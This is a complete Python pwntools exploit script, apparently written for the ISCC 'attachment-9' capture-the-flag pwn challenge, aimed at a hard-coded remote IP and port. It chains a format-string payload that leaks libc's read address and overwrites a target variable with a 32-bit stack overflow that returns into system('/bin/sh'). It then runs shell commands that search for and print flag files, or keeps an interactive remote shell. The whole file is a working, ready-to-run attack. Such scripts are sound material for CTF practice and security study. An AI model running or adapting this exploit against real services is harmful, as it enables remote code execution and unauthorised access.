#!/usr/bin/env python3
"""Exploit the attachment-9 pwn challenge and print the flag."""

from __future__ import annotations

import argparse
import re
import time
from pathlib import Path

from pwn import ELF, context, flat, p32, remote


DEFAULT_BINARY = Path(r"C:\Users\fxy-g\Downloads\attachment-9 (1)")
DEFAULT_HOST = "39.96.193.120"
DEFAULT_PORT = 10000
OFFSET = 0x94

# Matches Ubuntu 20.04 i386 libc 2.31 used by the remote target.
READ_OFF = 0x000F0790
SYSTEM_OFF = 0x00041360
BINSH_OFF = 0x0018C363

FLAG_RE = re.compile(rb"ISCC\{[^}\n]+\}")


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Exploit the attachment-9 pwn challenge."
    )
    parser.add_argument(
        "--host",
        default=DEFAULT_HOST,
        help=f"Target host (default: {DEFAULT_HOST})",
    )
    parser.add_argument(
        "--port",
        type=int,
        default=DEFAULT_PORT,
        help=f"Target port (default: {DEFAULT_PORT})",
    )
    parser.add_argument(
        "--binary",
        type=Path,
        default=DEFAULT_BINARY,
        help=f"Local challenge binary (default: {DEFAULT_BINARY})",
    )
    parser.add_argument(
        "--sleep",
        type=float,
        default=0.6,
        help="Delay before sending post-exploitation commands",
    )
    parser.add_argument(
        "--cmd",
        default=(
            "echo START; "
            "cat /flag* 2>/dev/null; "
            "cat /home/*/flag* 2>/dev/null; "
            "find / -maxdepth 3 -name 'flag*' -exec cat {} \\; 2>/dev/null; "
            "exit"
        ),
        help="Command to run after getting a shell",
    )
    parser.add_argument(
        "--interactive",
        action="store_true",
        help="Keep an interactive shell instead of auto-running --cmd",
    )
    parser.add_argument(
        "--log-level",
        default="warning",
        choices=["debug", "info", "warning", "error"],
        help="Pwntools log level",
    )
    return parser.parse_args()


def build_fmt_payload(elf: ELF) -> bytes:
    return (
        p32(elf.got["read"])
        + p32(elf.symbols["target_val"])
        + b"%4$.4s%1$249x%5$hhn"
    )


def leak_read_and_unlock(io, elf: ELF) -> int:
    io.recvuntil(b"everything.")
    io.send(build_fmt_payload(elf))
    io.recvuntil(b"Hope you have a good time here.\n")

    blob = io.recvn(12)
    read_leak = int.from_bytes(blob[8:12], "little")

    io.recvuntil(b"Input:\n")
    return read_leak


def build_overflow_payload(system_addr: int, binsh_addr: int) -> bytes:
    return flat(
        b"A" * OFFSET,
        system_addr,
        0xDEADBEEF,
        binsh_addr,
        word_size=32,
    )


def run_cmd(io, cmd: str, delay: float) -> bytes:
    io.send(build_overflow_payload(io.system_addr, io.binsh_addr))
    time.sleep(delay)
    io.sendline(cmd.encode())
    return io.recvrepeat(8)


def exploit(args: argparse.Namespace) -> bytes:
    binary_path = args.binary.expanduser().resolve()
    context.clear(arch="i386")
    context.log_level = args.log_level
    elf = ELF(str(binary_path), checksec=False)

    with remote(args.host, args.port) as io:
        read_leak = leak_read_and_unlock(io, elf)
        libc_base = read_leak - READ_OFF
        io.system_addr = libc_base + SYSTEM_OFF
        io.binsh_addr = libc_base + BINSH_OFF

        if args.interactive:
            io.send(build_overflow_payload(io.system_addr, io.binsh_addr))
            time.sleep(args.sleep)
            io.interactive()
            return b""

        return run_cmd(io, args.cmd, args.sleep)


def main() -> int:
    args = parse_args()
    binary_path = args.binary.expanduser().resolve()
    if not binary_path.exists():
        raise SystemExit(f"[-] binary not found: {binary_path}")

    output = exploit(args)
    if not args.interactive:
        match = FLAG_RE.search(output)
        if match:
            print(match.group().decode())
        else:
            print(output.decode("latin1", "ignore"), end="")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
